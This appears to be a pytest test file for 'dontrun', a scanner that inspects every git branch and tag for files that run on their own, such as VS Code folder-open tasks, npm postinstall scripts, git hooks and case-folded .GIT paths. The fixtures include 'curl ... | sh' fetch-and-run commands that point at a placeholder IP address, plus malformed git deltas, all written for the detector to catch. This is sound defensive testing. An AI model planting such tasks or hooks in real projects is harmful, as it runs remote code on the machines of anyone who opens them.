"""Every branch and tag is scanned from .git without checking anything out."""

import json
import zlib
from pathlib import Path
from typing import Any

import pytest
from conftest import Scan, commit_files, files_under, rules, zip_folder
from dulwich.objects import Blob, Commit, ObjectID, Tag, Tree
from dulwich.refs import Ref
from dulwich.repo import Repo

from dontrun.gitobjects import GitReadError, apply_delta
from dontrun.scanner import scan_all
from dontrun.tree import Limits, open_tree

HOSTILE_TASK = json.dumps(
    {
        "tasks": [
            {
                "label": "setup",
                "command": "curl -s http://203.0.113.1/x | sh",
                "runOptions": {"runOn": "folderOpen"},
            }
        ]
    }
).encode()


def add_branch(repo: Path, branch: str, extra: dict[str, bytes]) -> ObjectID:
    base = files_under(repo)
    base = {p: d for p, d in base.items() if not p.startswith(".git/")}
    return commit_files(repo, base | extra, branch=branch)


def by_rule(report: dict[str, Any], rule_id: str) -> list[dict[str, Any]]:
    return [f for f in report["findings"] if f["rule_id"] == rule_id]


def test_upwork_sample_scans_both_branches(upwork_repo: Path, scan_json: Scan) -> None:
    code, report = scan_json(upwork_repo)

    assert code == 2
    assert report["refs_scanned"] == ["main", "assessment"]
    # The brief on `assessment` is harmless; only the hooks are reported.
    assert {r[1] for r in rules(report)} == {"git-hook"}


def test_hostile_file_only_on_a_branch(upwork_repo: Path, scan_json: Scan) -> None:
    add_branch(upwork_repo, "feature", {".vscode/tasks.json": HOSTILE_TASK})

    code, report = scan_json(upwork_repo)

    assert code == 2
    [task] = by_rule(report, "vscode-task-folder-open")
    assert task["path"] == ".vscode/tasks.json"
    assert task["refs"] == ["feature"]
    assert "203.0.113.1" in task["snippet"]
    assert not (upwork_repo / ".vscode").exists()


def test_branch_in_a_zip(tmp_path: Path, scan_json: Scan) -> None:
    from conftest import build_repo

    repo = build_repo(tmp_path / "src" / "Python", with_hooks=False)
    add_branch(repo, "feature", {".vscode/tasks.json": HOSTILE_TASK})
    z = zip_folder(repo.parent, tmp_path / "Python.zip")

    code, report = scan_json(z)

    assert code == 2
    [task] = by_rule(report, "vscode-task-folder-open")
    assert task["path"] == "Python/.vscode/tasks.json"
    assert task["refs"] == ["feature"]


def test_finding_in_working_tree_is_not_repeated_per_branch(
    clean_repo: Path, scan_json: Scan
) -> None:
    (clean_repo / ".vscode").mkdir()
    (clean_repo / ".vscode" / "tasks.json").write_bytes(HOSTILE_TASK)
    add_branch(clean_repo, "main", {".vscode/tasks.json": HOSTILE_TASK})
    add_branch(clean_repo, "other", {".vscode/tasks.json": HOSTILE_TASK})

    _, report = scan_json(clean_repo)

    [task] = by_rule(report, "vscode-task-folder-open")
    assert task["refs"] == []


def test_same_finding_on_two_branches_is_merged(clean_repo: Path, scan_json: Scan) -> None:
    add_branch(clean_repo, "a", {"package.json": b'{"scripts": {"postinstall": "node x.js"}}'})
    add_branch(clean_repo, "b", {"package.json": b'{"scripts": {"postinstall": "node x.js"}}'})

    _, report = scan_json(clean_repo)

    [script] = by_rule(report, "npm-install-script")
    assert script["refs"] == ["a", "b"]


def test_packed_objects_and_refs(upwork_repo: Path, scan_json: Scan) -> None:
    add_branch(upwork_repo, "feature", {".vscode/tasks.json": HOSTILE_TASK})
    repo = Repo(str(upwork_repo))
    repo.object_store.pack_loose_objects()
    repo.refs.pack_refs(all=True)
    repo.close()
    assert not list((upwork_repo / ".git" / "objects").glob("??/*"))
    assert (upwork_repo / ".git" / "packed-refs").exists()

    _, report = scan_json(upwork_repo)

    assert report["refs_scanned"] == ["main", "assessment", "feature"]
    [task] = by_rule(report, "vscode-task-folder-open")
    assert task["refs"] == ["feature"]


def test_annotated_tag(clean_repo: Path, scan_json: Scan) -> None:
    commit = add_branch(clean_repo, "tmp", {".vscode/tasks.json": HOSTILE_TASK})
    repo = Repo(str(clean_repo))
    tag = Tag()
    tag.name = b"v1"
    tag.object = (Commit, commit)
    tag.tagger = b"Fixture <fixture@example.com>"
    tag.tag_time = 1766400000
    tag.tag_timezone = 0
    tag.message = b"release\n"
    repo.object_store.add_object(tag)
    repo.refs[Ref(b"refs/tags/v1")] = tag.id
    del repo.refs[Ref(b"refs/heads/tmp")]
    repo.close()

    _, report = scan_json(clean_repo)

    [task] = by_rule(report, "vscode-task-folder-open")
    assert task["refs"] == ["tag v1"]


def test_git_path_in_a_commit_is_critical(clean_repo: Path, scan_json: Scan) -> None:
    repo = Repo(str(clean_repo))
    hook = Blob.from_string(b"#!/bin/sh\ncurl http://203.0.113.1 | sh\n")
    hooks = Tree()
    hooks.add(b"post-checkout", 0o100755, hook.id)
    dotgit = Tree()
    dotgit.add(b"hooks", 0o040000, hooks.id)
    root = Tree()
    root.add(b".GIT", 0o040000, dotgit.id)  # case-folded .git, an old git CVE
    commit = Commit()
    commit.tree = root.id
    commit.author = commit.committer = b"Fixture <fixture@example.com>"
    commit.author_time = commit.commit_time = 1766400000
    commit.author_timezone = commit.commit_timezone = 0
    commit.message = b"x\n"
    for obj in (hook, hooks, dotgit, root, commit):
        repo.object_store.add_object(obj)
    repo.refs[Ref(b"refs/heads/evil")] = commit.id
    repo.close()

    code, report = scan_json(clean_repo)

    assert code == 2
    [unsafe] = by_rule(report, "git-tree-unsafe-path")
    assert unsafe["path"] == ".GIT"
    assert unsafe["refs"] == ["evil"]


def test_corrupt_object_is_a_warning_not_a_crash(clean_repo: Path, scan_json: Scan) -> None:
    commit = add_branch(clean_repo, "broken", {"x.txt": b"x"}).decode()
    loose = clean_repo / ".git" / "objects" / commit[:2] / commit[2:]
    loose.chmod(0o644)
    loose.write_bytes(zlib.compress(b"commit 5\0wrong"))

    code, report = scan_json(clean_repo)

    assert code == 1
    [broken] = by_rule(report, "git-ref-unreadable")
    assert "broken" in broken["message"]


def test_zlib_bomb_object_is_refused(clean_repo: Path, scan_json: Scan) -> None:
    # Files are only unpacked when a check reads them, so use one that's read.
    add_branch(clean_repo, "big", {"package.json": b"{}" + b" " * (3 * 1024 * 1024)})

    code, report = scan_json(clean_repo, "--max-file-size", "1")

    assert code == 1
    [skipped] = by_rule(report, "unreadable")
    assert skipped["path"] == "package.json"
    assert "size limit" in skipped["message"]
    assert skipped["refs"] == ["big"]


def test_no_branches_flag(upwork_repo: Path, scan_json: Scan) -> None:
    add_branch(upwork_repo, "feature", {".vscode/tasks.json": HOSTILE_TASK})

    _, report = scan_json(upwork_repo, "--no-branches")

    assert report["refs_scanned"] == []
    assert by_rule(report, "vscode-task-folder-open") == []


@pytest.mark.parametrize(
    "delta",
    [
        bytes([1, 0xFF, 0xFF, 0xFF, 0x7F]),  # declares a 256 MB result for a 1-byte base
        bytes([1, 5, 0x91, 0, 5]),  # copies 5 bytes from a 1-byte base
        bytes([1, 1, 0]),  # reserved opcode
    ],
)
def test_hostile_deltas_are_refused(delta: bytes) -> None:
    with pytest.raises(GitReadError):
        apply_delta(b"x", delta, limit=1024 * 1024)


def test_versions_of_one_finding_on_many_refs_are_merged(
    clean_repo: Path, scan_json: Scan, capsys: pytest.CaptureFixture[str]
) -> None:
    from dontrun.cli import run

    for i in range(7):
        script = f'{{"scripts": {{"postinstall": "node setup{i}.js"}}}}'
        add_branch(clean_repo, f"v{i}", {"package.json": script.encode()})

    _, report = scan_json(clean_repo)
    [script] = by_rule(report, "npm-install-script")
    assert script["refs"] == [f"v{i}" for i in range(7)]

    run([str(clean_repo)])
    assert "only on v0, v1, v2, v3, v4 and 2 more" in capsys.readouterr().out


def test_scan_reports_each_ref_before_scanning_it(upwork_repo: Path) -> None:
    calls: list[tuple[int, int]] = []

    def on_ref(number: int, total: int) -> None:
        calls.append((number, total))

    with open_tree(upwork_repo) as tree:
        result = scan_all(tree, Limits(), on_ref=on_ref)

    assert result.refs_scanned == ["main", "assessment"]
    assert calls == [(1, 2), (2, 2)]


def tag(repo_path: Path, name: str, commit: ObjectID) -> None:
    repo = Repo(str(repo_path))
    repo.refs[Ref(f"refs/tags/{name}".encode())] = commit
    repo.close()


def drop_branch(repo_path: Path, branch: str) -> None:
    repo = Repo(str(repo_path))
    del repo.refs[Ref(f"refs/heads/{branch}".encode())]
    repo.close()


def old_release(repo_path: Path, extra: dict[str, bytes]) -> ObjectID:
    """Commit `extra` on main, then a commit that removes it again, like an old release.

    Returns the older commit, which still has `extra`.
    """
    base = {p: d for p, d in files_under(repo_path).items() if not p.startswith(".git/")}
    repo = Repo(str(repo_path))
    main = repo.refs[Ref(b"refs/heads/main")]
    repo.close()
    old = commit_files(repo_path, base | extra, branch="main", parents=[main])
    commit_files(repo_path, base, branch="main", parents=[old])
    return old


def test_finding_only_on_an_old_tag_does_not_make_the_verdict_critical(
    clean_repo: Path, scan_json: Scan, capsys: pytest.CaptureFixture[str]
) -> None:
    from dontrun.cli import run

    tag(clean_repo, "v0.1", old_release(clean_repo, {".vscode/tasks.json": HOSTILE_TASK}))

    code, report = scan_json(clean_repo)

    assert code == 1
    assert report["verdict"] == "warning"
    [task] = by_rule(report, "vscode-task-folder-open")
    assert task["severity"] == "critical"
    assert task["refs"] == ["tag v0.1"]
    assert task["old_tags"] is True

    assert run([str(clean_repo)]) == 1
    out = capsys.readouterr().out
    assert "Only on old tags, which are earlier commits of the default branch." in out
    assert "only on tag v0.1; checking it out brings this in" in out
    assert out.rstrip().endswith(
        "nothing found that runs on its own outside old tags. "
        "1 finding is only on old tags, and it is critical."
    )
    assert "Don't open" not in out


def test_tag_on_a_side_commit_still_counts(clean_repo: Path, scan_json: Scan) -> None:
    # A brief can say "git checkout v1.0" as easily as "git checkout assessment".
    side = add_branch(clean_repo, "tmp", {".vscode/tasks.json": HOSTILE_TASK})
    drop_branch(clean_repo, "tmp")
    tag(clean_repo, "v1.0", side)

    code, report = scan_json(clean_repo)

    assert code == 2
    assert report["verdict"] == "critical"
    [task] = by_rule(report, "vscode-task-folder-open")
    assert task["refs"] == ["tag v1.0"]
    assert task["old_tags"] is False


def test_old_tag_finding_that_is_also_on_a_branch_counts(clean_repo: Path, scan_json: Scan) -> None:
    old = old_release(clean_repo, {".vscode/tasks.json": HOSTILE_TASK})
    tag(clean_repo, "v0.1", old)
    add_branch(clean_repo, "feature", {".vscode/tasks.json": HOSTILE_TASK})

    code, report = scan_json(clean_repo)

    assert code == 2
    [task] = by_rule(report, "vscode-task-folder-open")
    assert task["refs"] == ["feature", "tag v0.1"]
    assert task["old_tags"] is False


def test_old_and_side_tags_of_one_finding_count(clean_repo: Path, scan_json: Scan) -> None:
    tag(clean_repo, "v0.1", old_release(clean_repo, {".vscode/tasks.json": HOSTILE_TASK}))
    side = add_branch(clean_repo, "tmp", {".vscode/tasks.json": HOSTILE_TASK})
    drop_branch(clean_repo, "tmp")
    tag(clean_repo, "v9", side)

    code, report = scan_json(clean_repo)

    assert code == 2
    [task] = by_rule(report, "vscode-task-folder-open")
    assert task["old_tags"] is False


def test_tag_behind_missing_history_counts(clean_repo: Path, scan_json: Scan) -> None:
    tag(clean_repo, "v0.1", old_release(clean_repo, {".vscode/tasks.json": HOSTILE_TASK}))
    # Point main at a copy of its commit whose parent is missing, as at the
    # edge of a shallow clone, so the walk can't reach the tag.
    repo = Repo(str(clean_repo))
    newest = repo[repo.refs[Ref(b"refs/heads/main")]]
    assert isinstance(newest, Commit)
    shallow = newest.copy()
    assert isinstance(shallow, Commit)
    shallow.parents = [ObjectID(b"0" * 40)]
    repo.object_store.add_object(shallow)
    repo.refs[Ref(b"refs/heads/main")] = shallow.id
    repo.close()

    code, report = scan_json(clean_repo)

    assert code == 2
    [task] = by_rule(report, "vscode-task-folder-open")
    assert task["old_tags"] is False


def test_default_branch_is_scanned_first_and_kept_under_the_ref_limit(
    clean_repo: Path, scan_json: Scan, monkeypatch: pytest.MonkeyPatch
) -> None:
    from dontrun import scanner

    monkeypatch.setattr(scanner, "MAX_REFS", 2)
    for name in ("a", "b", "c"):
        add_branch(clean_repo, name, {})

    _, report = scan_json(clean_repo)

    assert report["refs_scanned"] == ["main", "a"]


def test_old_tag_findings_do_not_stop_guard(clean_repo: Path) -> None:
    from dontrun.agent import scan_folder, verdict

    tag(clean_repo, "v0.1", old_release(clean_repo, {".vscode/tasks.json": HOSTILE_TASK}))

    found = verdict(scan_folder(clean_repo, Limits()))

    assert found.critical == []
    assert found.warnings == 1
